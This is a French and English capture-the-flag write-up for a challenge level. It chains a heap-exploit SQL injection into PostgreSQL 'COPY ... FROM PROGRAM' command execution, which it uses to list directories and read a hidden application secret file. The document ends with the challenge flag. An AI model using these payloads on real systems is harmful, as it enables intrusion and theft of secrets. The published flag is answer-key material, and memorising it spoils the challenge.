# NanoControl - Server (4/7)

## Solution (FR)

Ce niveau est une suite directe du niveau 2. On ne reçoit pas de nouveau client ni de code source du serveur: l'objectif est de réutiliser l'injection SQL obtenue avec le client NanoControl pour pivoter vers le serveur d'application.

Pour résumer rapidement le niveau 2:

- on leak l'adresse de `current_session_id` avec l'index `10` de `display_hive_info`;
- on utilise les fonctions de gestion des hives pour faire du tcache poisoning;
- on force une allocation à retourner le buffer `current_session_id`;
- on écrit un payload SQL dans ce buffer;
- `push_modifications()` envoie ensuite une requête du genre:

```sql
INSERT INTO new_hive_requests (session_id) VALUES ('');<SQL> --');
```

On a donc une primitive SQL arbitraire, mais avec une contrainte de taille. Comme au niveau 2, le plus simple est de réutiliser la fonction `sqli()` du solve et d'exfiltrer les résultats via la table `hives`, parce que le menu "Get global NanoBot hives status" affiche:

```sql
SELECT hive_name, population FROM hives;
```

On commence par regarder ce qu'il y a dans les tables plus normales de la base de données. Pour éviter les payloads trop longs, on crée des vues avec des noms courts:

```sql
CREATE VIEW c AS SELECT * FROM information_schema.columns WHERE table_name='users'
CREATE VIEW d AS SELECT * FROM information_schema.columns WHERE table_name='settings'
```

Ensuite, on affiche les colonnes de ces tables en les insérant dans `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM c
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM d
```

On peut aussi dumper directement le contenu de `settings`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),setting_key,0 FROM settings
INSERT INTO hives SELECT nextval('hives_id_seq'),setting_value,0 FROM settings
```

C'est utile pour comprendre la base de données, mais le niveau nous donne un indice plus important: le serveur d'application et la base de données roulent sur la même machine.

Comme on a une SQLi sur PostgreSQL, il faut penser à `COPY ... FROM PROGRAM`. Cette fonctionnalité permet à PostgreSQL d'exécuter une commande système et de copier sa sortie dans une table.

On ne peut toujours pas lire la sortie directement, donc on la met dans une table qui existe déjà:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la .'
```

Puis on affiche le contenu de `new_hive_requests` avec la même technique que d'habitude:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),session_id,0 FROM new_hive_requests
```

Ça confirme qu'on arrive à exécuter des commandes sur la machine où tourne la base de données.

La description du challenge nous dit que le serveur d'application roule sur la même machine. On cherche donc le répertoire de l'application:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la ../../../../../../../app'
```

Dans `/app`, on trouve un fichier caché qui ressemble fortement à un secret du serveur:

```text
.application_server.*
```

Il reste seulement à le lire:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'cat /app/.application_server.*'
```

Puis on affiche encore une fois les lignes copiées dans `new_hive_requests`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),session_id,0 FROM new_hive_requests
```

Avec ça, on obtient le code source complet du serveur d'application.

[Code source du serveur](artefacts/server_extracted.py)

![flag](artefacts/image.png)

## Solution (EN)

This level is a direct continuation of level 2. We do not get a new client or the server source code: the goal is to reuse the SQL injection obtained through the NanoControl client and pivot to the application server.

Quick recap of level 2:

- leak the `current_session_id` address with index `10` in `display_hive_info`;
- use the hive management functions to perform tcache poisoning;
- force an allocation to return the `current_session_id` buffer;
- write a SQL payload into that buffer;
- `push_modifications()` then sends a query like:

```sql
INSERT INTO new_hive_requests (session_id) VALUES ('');<SQL> --');
```

So we have an arbitrary SQL primitive, with a length constraint. As in level 2, the easiest path is to reuse the `sqli()` function from the solve script and exfiltrate results through the `hives` table, because the "Get global NanoBot hives status" menu option displays:

```sql
SELECT hive_name, population FROM hives;
```

We start by looking at the more normal database tables. To keep payloads short, we create views with short names:

```sql
CREATE VIEW c AS SELECT * FROM information_schema.columns WHERE table_name='users'
CREATE VIEW d AS SELECT * FROM information_schema.columns WHERE table_name='settings'
```

Then we display the columns of these tables by inserting them into `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM c
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM d
```

We can also dump the contents of `settings` directly:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),setting_key,0 FROM settings
INSERT INTO hives SELECT nextval('hives_id_seq'),setting_value,0 FROM settings
```

This is useful to understand the database, but the challenge gives us a more important hint: the application server and the database run on the same machine.

Since we have a PostgreSQL SQLi, we should think about `COPY ... FROM PROGRAM`. This feature lets PostgreSQL execute a system command and copy its output into a table.

We still cannot read the output directly, so we store it in an existing table:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la .'
```

Then we display the contents of `new_hive_requests` using the same trick as before:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),session_id,0 FROM new_hive_requests
```

This confirms that we can execute commands on the machine running the database.

The challenge description says that the application server runs on the same machine. So we look for the application directory:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'ls -la ../../../../../../../app'
```

Inside `/app`, we find a hidden file that strongly looks like an application server secret:

```text
.application_server.*
```

We only need to read it:

```sql
COPY new_hive_requests (session_id) FROM PROGRAM 'cat /app/.application_server.*'
```

Then we display the lines copied into `new_hive_requests` one last time:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),session_id,0 FROM new_hive_requests
```

With this, we obtain the complete application server source code.

[Server source code](artefacts/server_extracted.py)

![flag](artefacts/image.png)

## Flag

`DCI{4-6f9ebb47-f2a4-41bb-a8b4-ff080705787e}`
